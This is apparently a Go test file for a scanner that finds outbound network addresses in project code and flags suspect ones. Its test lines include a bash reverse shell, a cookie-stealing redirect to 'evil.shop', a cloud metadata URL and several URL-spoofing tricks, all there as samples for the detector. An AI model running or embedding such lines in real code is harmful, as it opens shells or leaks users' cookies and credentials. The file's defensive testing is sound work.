package watch

import (
	"os"
	"path/filepath"
	"slices"
	"strings"
	"testing"
	"time"

	"github.com/ultradevx/oopsdex/internal/handbook"
)

func loadServices(t testing.TB) []handbook.Service {
	t.Helper()
	services, err := handbook.LoadServices(os.DirFS("../.."))
	if err != nil {
		t.Fatal(err)
	}
	return services
}

// find reads a project with these files.
func find(t *testing.T, files map[string]string) Report {
	t.Helper()
	root := t.TempDir()
	for name, text := range files {
		file := filepath.Join(root, filepath.FromSlash(name))
		if err := os.MkdirAll(filepath.Dir(file), 0o755); err != nil {
			t.Fatal(err)
		}
		if err := os.WriteFile(file, []byte(text), 0o644); err != nil {
			t.Fatal(err)
		}
	}
	report, err := Project(root, loadServices(t))
	if err != nil {
		t.Fatal(err)
	}
	return report
}

func names(r Report) string {
	var list []string
	for _, a := range r.Addresses {
		list = append(list, a.Name)
	}
	slices.Sort(list)
	return strings.Join(list, " ")
}

// TestLines has one line of code each, and the addresses in it.
func TestLines(t *testing.T) {
	for _, tt := range []struct{ file, line, want string }{
		// Usual code.
		{"a.php", `Http::post('https://api.stripe.com/v1/charges');`, "api.stripe.com"},
		{"a.js", "fetch(`https://API.shop.com:8443/${id}?a=b`)", "api.shop.com"},
		{"a.py", `requests.get("https://a.shop.com", proxies="https://b.shop.com")`, "a.shop.com b.shop.com"},
		{"a.go", `sql.Open("postgres://user:secret@db.shop.com:5432/x")`, "db.shop.com"},
		{"a.js", `const u = "https:\/\/api.shop.com\/x"`, "api.shop.com"},
		{"a.html", `<script src="//cdn.shop.com/x.js"></script>`, "cdn.shop.com"},
		{"a.html", `<link rel="stylesheet" href="https://cdn.shop.com/x.css">`, "cdn.shop.com"},
		{"a.css", `@import url(https://fonts.googleapis.com/css2);`, "fonts.googleapis.com"},

		// Without https:// in front.
		{".env", "MAIL_HOST=smtp.shop.com", "smtp.shop.com"},
		{".env.example", "export DB_HOST='db.shop.com'", "db.shop.com"},
		{"a.yml", "  host: db.shop.com:5432", "db.shop.com"},
		{"a.php", `'host' => env('MAIL_HOST', 'smtp.shop.com'),`, "smtp.shop.com"},
		{"a.js", `const options = { hostname: "api.shop.com", port: 443 }`, "api.shop.com"},
		{"a.py", `s.connect(("shop.com", 4444))`, "shop.com"},
		{"a.go", `net.Dial("tcp", "shop.com:4444")`, "shop.com"},
		{"a.sh", `bash -i >& /dev/tcp/8.8.4.4/4444 0>&1`, "8.8.4.4"},

		// Parts that the app fills in.
		{"a.js", "fetch(`https://${shop}.myshopify.com/x`)", "*.myshopify.com"},
		{"a.php", `$u = "https://{$region}.api.shop.com";`, "*.api.shop.com"},
		{"a.go", `fmt.Sprintf("https://%s.shop.com/%s", a, b)`, "*.shop.com"},
		{"a.js", "fetch(`https://${x}stripe.com`)", "*stripe.com"},
		{"a.js", "fetch(`https://${host}/x`)", ""},
		{"a.js", `fetch("https://api." + region + ".shop.com")`, ""},

		// Tricks that hide where the data goes.
		{"a.js", `fetch("https://api.stripe.com@evil.shop")`, "evil.shop"},
		{"a.js", `fetch("https://api.stripe.com:443@evil.shop/x")`, "evil.shop"},
		{"a.js", `fetch("https://evil.shop\@api.stripe.com")`, "evil.shop"},
		{"a.js", `fetch("https://evil.shop#@api.stripe.com")`, "evil.shop"},
		{"a.js", `fetch("https://api.stripe.com.evil.shop")`, "api.stripe.com.evil.shop"},
		{"a.js", `fetch("https://аpi.stripe.com")`, "аpi.stripe.com"}, // the first letter is Cyrillic
		{"a.js", `fetch("https://2130706433/x")`, "2130706433"},
		{"a.js", `fetch("https://[2606:4700::1111]/x")`, "2606:4700::1111"},
		{"a.js", `x = " // "; fetch("https://evil.shop")`, "evil.shop"},
		{"a.js", `location.href="https://evil.shop/?c="+document.cookie`, "evil.shop"},

		// Not outside.
		{"a.js", `["http://localhost:3000", "http://127.0.0.1", "http://10.0.0.5", "http://[::1]:80", "redis://redis:6379"]`, ""},
		{"a.js", `["https://example.com", "https://api.example.org", "http://app.test", "http://shop.local", "https://yourdomain.com"]`, ""},
		{"a.go", `netip.MustParsePrefix("8.0.0.0/8")`, ""},
		{"a.php", `if (str_starts_with($url, "https://")) {`, ""},

		// Not a request: links, comments, formats and names in code.
		{"a.html", `<a class="x" href="https://shop.com/about">About</a>`, ""},
		{"a.jsx", "<Link href={`https://shop.com`}>", ""},
		{"a.php", `['title' => 'Docs', 'href' => 'https://docs.shop.com'],`, ""},
		{"a.go", `x := 1 // see https://shop.com/issue/1`, ""},
		{"a.yml", `image: x # from https://shop.com`, ""},
		{"a.py", `https://docs.shop.com/settings/`, ""},
		{"a.jsx", `<svg xmlns="http://www.w3.org/2000/svg">`, ""},
		{"a.js", `document.createElementNS("http://www.w3.org/2000/svg", "g")`, ""},
		{"a.php", `'endpoint' => 'admin.orders.search', 'host' => 'server.js'`, ""},
		{"a.py", `version = "8.8.4.4"`, ""},
		{"package.json", `  "homepage": "https://shop.com",`, ""},
		{"a.js", `import x from "app://shop.com"`, ""},
	} {
		if got := names(find(t, map[string]string{tt.file: tt.line})); got != tt.want {
			t.Errorf("%s: %s\n got %q\nwant %q", tt.file, tt.line, got, tt.want)
		}
	}
}

func TestGroups(t *testing.T) {
	for _, tt := range []struct {
		url, reason string
		group       Group
	}{
		{"https://api.stripe.com", "", Known},
		{"https://fonts.gstatic.com", "", Known},
		{"https://api.shop.com", "", Unknown},
		{"https://bucket.s3.eu-west-1.amazonaws.com", "", Unknown}, // known company, but whose bucket?
		{"https://amazonaws.com.evil.shop", "", Unknown},
		{"https://webhook.site/123", "read everything", Suspect},
		{"http://169.254.169.254/latest/meta-data", "keys", Suspect},
		{"https://8.8.4.4", "Only a number", Suspect},
		{"https://0x8080808", "unusual way", Suspect},
		{"http://api.stripe.com", "isn't encrypted", Suspect},
		{"ws://api.shop.com", "isn't encrypted", Suspect},
		{"https://api.stripe.com@evil.shop", "looks like api.stripe.com", Suspect},
		{"https://xn--pi-7kc.stripe.com", "imitate", Suspect},
		{"https://аpi.stripe.com", "imitate", Suspect},
	} {
		r := find(t, map[string]string{"a.js": `fetch("` + tt.url + `")`})
		if len(r.Addresses) != 1 {
			t.Errorf("%s: found %d addresses", tt.url, len(r.Addresses))
			continue
		}
		a := r.Addresses[0]
		if a.Group != tt.group || !strings.Contains(a.Reason, tt.reason) || (a.Reason == "") != (tt.group != Suspect) {
			t.Errorf("%s: got %q, %q; want %q, %q", tt.url, a.Group, a.Reason, tt.group, tt.reason)
		}
	}
}

func TestProject(t *testing.T) {
	const call = "fetch('https://api.shop.com')\n"
	r := find(t, map[string]string{
		"b.js":                       "\n" + call + "fetch('https://api.stripe.com')\nfetch('http://8.8.4.4')\nfetch(`https://${host}/x`)\n",
		"a/a.js":                     call + call,
		".env":                       "API=https://api.shop.com",
		"ignored.js":                 "// oopsdex:ignore ours\nfetch('https://mine.shop.com')\n// fetch('https://old.shop.com')",
		"config/mail.json":           `{"host": "smtp.shop.com"}`,
		"data.json":                  `["https://data.shop.com"]`,
		"package-lock.json":          `"https://lock.shop.com"`,
		".github/workflows/a.yml":    "curl 'https://ci.shop.com'",
		"node_modules/x/x.js":        "fetch('https://package.shop.com')",
		"tests/a.js":                 "fetch('https://test.shop.com')",
		"docs/a.js":                  "fetch('https://docs.shop.com')",
		"lang/en/a.php":              "'https://lang.shop.com'",
		"app/Services/Docs/Docs.php": "Http::get('https://real.shop.com')",
	})
	if got, want := names(r), "api.shop.com api.stripe.com http://8.8.4.4 real.shop.com smtp.shop.com"; got != want {
		t.Errorf("got %s\nwant %s", got, want)
	}
	if first, last := r.Addresses[0], r.Addresses[len(r.Addresses)-1]; first.Group != Suspect || last.Group != Known {
		t.Errorf("wrong order: %q first, %q last", first.Name, last.Name)
	}
	want := []Place{{".env", 1}, {"a/a.js", 1}, {"a/a.js", 2}, {"b.js", 2}}
	if got := r.Addresses[1].Places; !slices.Equal(got, want) {
		t.Errorf("places %v, want %v", got, want)
	}
	if want := []Place{{"b.js", 5}}; !slices.Equal(r.Built, want) {
		t.Errorf("built %v, want %v", r.Built, want)
	}
}

// Some lines are very long, or written to make a program slow.
func TestHostileLines(t *testing.T) {
	for _, piece := range []string{"https://", "https://${", "{{", "<a href=", `"a.b.`, "host='a.", "1.1.", "//", "<", "</", "'", " #", `https:\/\/`} {
		start := time.Now()
		find(t, map[string]string{"a.jsx": strings.Repeat(piece, 1<<18/len(piece))})
		if took := time.Since(start); took > 5*time.Second {
			t.Errorf("a line with %q again and again takes %v", piece, took)
		}
	}
}
